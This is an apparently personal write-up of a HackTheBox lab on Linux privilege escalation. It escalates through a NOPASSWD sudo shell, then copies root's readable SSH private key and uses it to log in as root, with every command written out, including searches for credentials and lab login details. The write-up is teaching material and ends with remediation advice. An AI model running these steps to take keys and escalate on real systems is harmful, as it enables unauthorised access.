# HackTheBox: Getting Started - Privilege Escalation Writeup

## Lab Overview

| Property | Value |
|----------|-------|
| Platform | HackTheBox |
| Module | Getting Started |
| Section | Privilege Escalation |
| Difficulty | Easy |
| Skills | Linux Privilege Escalation, Sudo Abuse, SSH Key Exploitation |

## Objective

Escalate privileges from `user1` → `user2` → `root` to capture two flags:
- `/home/user2/flag.txt`
- `/root/flag.txt`

---

## Initial Access

Connected to the target via SSH with provided credentials:

```bash
ssh user1@83.136.249.34 -p 42949
# Password: password1
```

---

## Privilege Escalation: user1 → user2

### Enumeration

Checked sudo privileges for the current user:

```bash
user1@target:~$ sudo -l
```

**Output:**
```
User user1 may run the following commands:
    (user2 : user2) NOPASSWD: /bin/bash
```

### Exploitation

The user1 account can execute `/bin/bash` as user2 without a password. This is a direct path to lateral movement.

```bash
user1@target:~$ sudo -u user2 /bin/bash
user2@target:~$ whoami
user2
```

### Flag 1

```bash
user2@target:~$ cat /home/user2/flag.txt
```

---

## Privilege Escalation: user2 → root

### Enumeration

Checked sudo privileges for user2:

```bash
user2@target:~$ sudo -l
[sudo] password for user2:
```

Password required - this path is blocked.

### Failed Attempts

Before finding the successful path, several enumeration techniques were attempted:

**1. Sudo Privileges Check (Blocked)**
```bash
user2@target:~$ sudo -l
[sudo] password for user2:
```
Result: Password required - no NOPASSWD entries for user2.

**2. SUID Binary Search**
```bash
user2@target:~$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/su
/usr/bin/mount
/usr/bin/umount
/usr/bin/sudo
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```
Result: Only standard SUID binaries - no exploitable custom binaries.

**3. Web Config Files Search**
```bash
user2@target:~$ cat /var/www/html/*.php 2>/dev/null
user2@target:~$ find / -name "config.php" 2>/dev/null | xargs cat 2>/dev/null
user2@target:~$ grep -r "password" /var/www/ 2>/dev/null
```
Result: No web applications or config files with exposed credentials.

**4. Bash History Check**
```bash
user2@target:~$ cat /root/.bash_history
exit
```
Result: History cleared - only "exit" command logged.

**5. Vim History Check**
```bash
user2@target:~$ cat /root/.viminfo
```
Result: Only showed Apache config file edits - no passwords or sensitive data.

**6. Direct Flag Read Attempt**
```bash
user2@target:~$ cat /root/flag.txt
cat: /root/flag.txt: Permission denied
```
Result: Flag only readable by root (`-rw-------`), despite `/root` directory being accessible.

**7. SSH Connection Failures**

First attempt - localhost default port:
```bash
user2@target:~$ ssh root@localhost -i /tmp/key
ssh: connect to host localhost port 22: Connection refused
```
Result: SSH not running on default port 22.

Second attempt - external IP with lab port:
```bash
user2@target:~$ ssh root@83.136.249.34 -p 42949 -i /tmp/key
```
Result: Connection timeout - port mapping doesn't work for internal connections.

**8. Password Grep in System Configs**
```bash
user2@target:~$ grep -r "pass" /etc/*.conf 2>/dev/null
```
Result: Only default system references to "password" - no actual credentials.

### Successful Enumeration

Checked for readable sensitive files in root's home directory:

```bash
user2@target:~$ ls -la /root/
```

**Output:**
```
drwxr-x--- 1 root user2 4096 Feb 12  2021 .
drwxr-xr-x 1 root root  4096 Dec  3 21:27 ..
-rwxr-x--- 1 root user2    5 Aug 19  2020 .bash_history
-rwxr-x--- 1 root user2 3106 Dec  5  2019 .bashrc
-rwxr-x--- 1 root user2  161 Dec  5  2019 .profile
drwxr-x--- 1 root user2 4096 Feb 12  2021 .ssh
-rwxr-x--- 1 root user2 1309 Aug 19  2020 .viminfo
-rw------- 1 root root    33 Feb 12  2021 flag.txt
```

**Key Finding:** The `/root/.ssh/` directory is readable by the `user2` group.

Checked SSH directory contents:

```bash
user2@target:~$ ls -la /root/.ssh/
```

**Output:**
```
-rw------- 1 root root   571 Feb 12  2021 authorized_keys
-rw-r--r-- 1 root root  2602 Feb 12  2021 id_rsa
-rw-r--r-- 1 root root   571 Feb 12  2021 id_rsa.pub
```

**Critical Finding:** Root's private SSH key (`id_rsa`) is world-readable!

### Exploitation

Copied the private key and set proper permissions:

```bash
user2@target:~$ cp /root/.ssh/id_rsa /tmp/key
user2@target:~$ chmod 600 /tmp/key
```

Discovered SSH was running on a non-standard port:

```bash
user2@target:~$ cat /etc/ssh/sshd_config | grep Port
Port 80
```

### SSH Port Discovery

After the initial SSH connection failures, discovered the actual SSH port:

```bash
user2@target:~$ cat /etc/ssh/sshd_config | grep Port
Port 80
```

**Key Learning:** SSH was configured on port 80 internally (non-standard), which is why connections to port 22 (default) and the external lab port failed.

### Successful Connection

Connected as root using the private key on the correct internal port:

```bash
user2@target:~$ ssh root@127.0.0.1 -p 80 -i /tmp/key
root@target:~# whoami
root
```

### Flag 2

```bash
root@target:~# cat /root/flag.txt
```

---


## Vulnerabilities Exploited

| Vulnerability | Description | Impact |
|---------------|-------------|--------|
| Sudo Misconfiguration | user1 can run `/bin/bash` as user2 without password | Lateral movement to user2 |
| Insecure File Permissions | Root's SSH private key readable by user2 group | Full root access |
| Non-standard SSH Port | SSH on port 80 (minor obstacle) | Required discovery for exploitation |

---

## Lessons Learned

### From Failed Attempts

1. **Enumerate Everything**: Even when sudo is blocked, continue checking other vectors (SUID, file permissions, cron jobs, etc.)

2. **Don't Assume Default Ports**: SSH wasn't on port 22 - always verify service configurations with `/etc/ssh/sshd_config` or `ss -tlnp`

3. **Check File vs Directory Permissions**: The `/root` directory was accessible but individual files had different permissions - always check both

4. **Internal vs External Networking**: Lab port mappings may not work for internal connections - use `127.0.0.1` with the actual service port

5. **Persistence Pays Off**: Multiple failed attempts (SUID, web configs, bash history) before finding the SSH key vulnerability

### From Successful Exploitation

1. **Sudo Configuration Audit**: Always check `sudo -l` after gaining access - misconfigurations are common privilege escalation vectors.

2. **SSH Key Permissions**: SSH private keys should be restricted to `600` permissions and owned only by the user. Group-readable keys are a critical vulnerability.

3. **File System Permissions**: Home directories, especially `/root`, should not be accessible by non-privileged users or groups.

4. **Service Port Discovery**: Always check `/etc/ssh/sshd_config` or use `ss -tlnp` to identify service ports - they may not be on default ports.

## Tools Used

- SSH client
- Standard Linux commands (`sudo`, `ls`, `cat`, `chmod`, `cp`, `grep`)

---

## Remediation Recommendations

1. Remove NOPASSWD sudo entries or restrict them to non-shell commands
2. Set proper permissions on SSH keys: `chmod 600 /root/.ssh/id_rsa`
3. Restrict `/root` directory access: `chmod 700 /root`
4. Remove user2 from any group with access to root's files
5. Implement principle of least privilege across the system

---

## References

- [GTFOBins - Sudo](https://gtfobins.github.io/gtfobins/bash/#sudo)
- [HackTricks - Linux Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- [OWASP - Privilege Escalation](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/03-Testing_for_Privilege_Escalation)
